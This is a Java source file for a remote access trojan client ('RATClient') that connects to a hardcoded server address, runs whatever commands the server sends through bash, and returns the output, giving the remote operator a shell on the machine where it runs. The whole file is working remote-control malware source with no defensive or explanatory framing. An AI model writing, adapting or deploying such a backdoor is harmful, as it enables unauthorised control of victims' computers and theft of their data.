import java.io.*;
import java.net.*;

public class RATClient {
    public static void main(String[] args) {
        String serverIP = "172.20.10.4"; // IP of the server
        int port = 12345; // The same port as the server

        try {
            // Connect to the server at the specified IP and port
            Socket socket = new Socket(serverIP, port);
            System.out.println("Connected to server: " + serverIP);

            // Setup input/output streams for communication with the server
            BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream()));
            PrintWriter out = new PrintWriter(socket.getOutputStream(), true);

            // Read and print the welcome message from the server
            String welcomeMessage = in.readLine();
            System.out.println(welcomeMessage);

            // Continuously listen for commands from the server
            String command;
            while ((command = in.readLine()) != null) {
                // If the server sends 'exit', terminate the connection
                if (command.equalsIgnoreCase("exit")) {
                    break;
                }

                // Execute the received command
                String result = executeCommand(command);
                // Send the result back to the server
                out.println(result);
            }

            // Close the socket connection
            socket.close();
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    // Method to execute system commands and return the output
    private static String executeCommand(String command) {
        StringBuilder output = new StringBuilder();
        try {
            // Use ProcessBuilder to execute the command
            Process process = new ProcessBuilder("bash", "-c", command).start();
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));

            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }

            process.waitFor();
        } catch (IOException | InterruptedException e) {
            output.append("Error executing command: ").append(e.getMessage());
        }
        return output.toString();
    }
}
